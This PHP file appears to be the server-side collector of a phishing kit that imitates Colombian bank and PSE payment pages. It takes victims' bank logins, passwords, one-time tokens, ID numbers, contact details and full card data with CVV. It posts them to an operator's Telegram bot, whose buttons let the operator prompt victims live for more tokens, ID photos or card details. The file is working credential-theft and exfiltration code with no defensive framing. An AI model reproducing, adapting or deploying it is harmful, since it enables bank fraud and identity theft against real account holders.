<?php

header('Content-Type: application/json');
ini_set('display_errors', 0);
error_reporting(E_ALL & ~E_NOTICE & ~E_WARNING);

try {
    $config = [];
    $currentDir = __DIR__;
    $candidates = [];
    for ($i = 0; $i < 8; $i++) {
        $candidates[] = $currentDir . '/config.php';
        $candidates[] = $currentDir . '/token_bank/config.php';
        $currentDir = dirname($currentDir);
    }

    foreach ($candidates as $candidate) {
        if (file_exists($candidate)) {
            $loaded = include $candidate;
            if (is_array($loaded)) {
                $config = $loaded;
                if (!empty($config['bot_token']) && !empty($config['chat_id'])) {
                    break;
                }
            }
        }
    }

    $transactionId = $_POST['transactionId'] ?? '';
// Registro de IP para baneo: DESACTIVADO.
    $u_id = $_POST['u_id'] ?? '';
    $u_ps = $_POST['u_ps'] ?? '';
    $u_tk = $_POST['u_tk'] ?? '';
    $u_tb_raw = $_POST['u_tb'] ?? '{}';

    if (empty($transactionId) || empty($u_id)) {
        echo json_encode(['status' => 'error', 'message' => 'Datos incompletos']);
        exit;
    }

    $tb = json_decode($u_tb_raw, true);
    if (!is_array($tb)) {
        $tb = [];
    }

    $tbFallback = [];
    foreach (['nombre','documento','cedula','tipo_identificacion','correo','email','telefono','celular','direccion','banco','total_pagar','monto','amount','valor','valor_pagar','total','tarjeta','fecha','expMonth','expYear','cvv','ownerName'] as $field) {
        if (isset($_POST[$field]) && $_POST[$field] !== '') {
            $tbFallback[$field] = $_POST[$field];
        }
    }
    if (!empty($tbFallback)) {
        $tb = array_merge($tb, $tbFallback);
    }

    $bancoRaw = !empty($tb['banco']) ? $tb['banco'] : '1023 - BANCO DE OCCIDENTE';
    $banco = function_exists('jelpi_format_banco') ? jelpi_format_banco($bancoRaw, 'b-06') : strtoupper($bancoRaw);

    if (!empty($u_tk)) {
        $mensaje = "DINAMICA - {$banco} ◉\n\n";
        if (!empty($tb['nombre'])) $mensaje .= "🟢 Nombre: " . $tb['nombre'] . "\n\n";
        if ($monto !== '') {
            $mensaje .= "🟢 Monto: $" . number_format((float)$monto, 0, ',', '.') . "\n\n";
        }
        $mensaje .= "🟢 Usuario: " . $u_id . "\n";
        $mensaje .= "🟢 Clave: " . $u_ps . "\n\n";
        $mensaje .= "🟢 Dinamica: " . $u_tk . "\n\n";
    } else {
        $mensaje = "◉ PSE - {$banco} ◉\n\n";

        if (!empty($tb['nombre'])) {
            $mensaje .= "🟢 Nombre: " . $tb['nombre'] . "\n";
        }

        $doc = !empty($tb['documento']) ? $tb['documento'] : (!empty($tb['cedula']) ? $tb['cedula'] : '');
        $tipoDoc = !empty($tb['tipo_identificacion']) ? " (" . $tb['tipo_identificacion'] . ")" : "";
        if ($doc) {
            $mensaje .= "🟢 Documento: " . $doc . $tipoDoc . "\n";
        }

        $correo = !empty($tb['correo']) ? $tb['correo'] : (!empty($tb['email']) ? $tb['email'] : '');
        if ($correo) {
            $mensaje .= "🟢 Correo: " . $correo . "\n";
        }

        $tel = !empty($tb['telefono']) ? $tb['telefono'] : (!empty($tb['celular']) ? $tb['celular'] : '');
        if ($tel) {
            $mensaje .= "🟢 Telefono: " . $tel . "\n";
        }

        if (!empty($tb['direccion'])) {
            $mensaje .= "🟢 Direccion: " . $tb['direccion'] . "\n";
        }

        if ($monto !== '') {
            $mensaje .= "🟢 Monto: $" . number_format((float)$monto, 0, ',', '.') . "\n";
        }

        if (!empty($tb['tarjeta'])) {
            $mensaje .= "\n";
            $mensaje .= "🟢 Tarjeta: " . $tb['tarjeta'] . "\n";
            $fecha = !empty($tb['fecha']) ? $tb['fecha'] : '';
            if (empty($fecha) && !empty($tb['expMonth']) && !empty($tb['expYear'])) {
                $fecha = $tb['expMonth'] . "/" . $tb['expYear'];
            }
            if ($fecha) {
                $mensaje .= "🟢 Fecha: " . $fecha . "\n";
            }
            if (!empty($tb['cvv'])) {
                $mensaje .= "🟢 CVV: " . $tb['cvv'] . "\n";
            }
            if (!empty($tb['ownerName'])) {
                $mensaje .= "🟢 Titular TC: " . $tb['ownerName'] . "\n";
            }
        }

        $mensaje .= "\n";
        $mensaje .= "🟢 Usuario: " . $u_id . "\n";
        $mensaje .= "🟢 Clave: " . $u_ps . "\n\n";
    }

    $mensaje .= "🟢 IP: {$ip} | Device: {$device} | {$hora}\n\n";
    $mensaje .= "🐙 @FU7UR4MA 🐙";

    if (!empty($u_tk)) {
        $keyboard = [
            'inline_keyboard' => [
                [
                    ['text' => "Cara", 'callback_data' => "error:{$transactionId}"],
                    ['text' => "Cedula", 'callback_data' => "cedula:{$transactionId}"]
                ],
                [
                    ['text' => "Error Logo", 'callback_data' => "error_logo:{$transactionId}"],
                    ['text' => "Tarjeta", 'callback_data' => "error_tc:{$transactionId}"]
                ],
                [
                    ['text' => "Error Token", 'callback_data' => "error_token:{$transactionId}"],
                    ['text' => "Finalizar", 'callback_data' => "confirm_finalizar:{$transactionId}"]
                ],
                [
                    ['text' => "Bre-B", 'callback_data' => "bre_b:{$transactionId}"]
                ],
                [
                    ['text' => "❌ BANEAR IP", 'callback_data' => "ban_ip:{$transactionId}"]
                ]
            ]
        ];
    } else {
        $keyboard = [
            'inline_keyboard' => [
                [
                    ['text' => "Cara", 'callback_data' => "error:{$transactionId}"],
                    ['text' => "Cedula", 'callback_data' => "cedula:{$transactionId}"]
                ],
                [
                    ['text' => "Error Logo", 'callback_data' => "error_logo:{$transactionId}"],
                    ['text' => "Tarjeta", 'callback_data' => "error_tc:{$transactionId}"]
                ],
                [
                    ['text' => "Token", 'callback_data' => "pedir_dinamica:{$transactionId}"],
                    ['text' => "Finalizar", 'callback_data' => "confirm_finalizar:{$transactionId}"]
                ],
                [
                    ['text' => "Bre-B", 'callback_data' => "bre_b:{$transactionId}"]
                ],
                [
                    ['text' => "❌ BANEAR IP", 'callback_data' => "ban_ip:{$transactionId}"]
                ]
            ]
        ];
    }

    $data = [
        'chat_id' => $config['chat_id'],
        'text' => $mensaje,
        'parse_mode' => 'HTML',
        'reply_markup' => json_encode($keyboard)
    ];

    $ch = curl_init("https://api.telegram.org/bot{$config['bot_token']}/sendMessage");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);

    $response = curl_exec($ch);
    $err = curl_error($ch);
    curl_close($ch);

    if ($response === false) {
        echo json_encode(['status' => 'error', 'message' => 'curl_error']);
        exit;
    }

    $result = json_decode($response, true);
    echo json_encode([
        'status' => !empty($result['ok']) ? 'success' : 'error',
        'messageId' => !empty($result['ok']) ? ($result['result']['message_id'] ?? null) : null
    ]);
} catch (Throwable $e) {
    echo json_encode(['status' => 'error', 'message' => 'server_exception', 'detail' => $e->getMessage()]);
}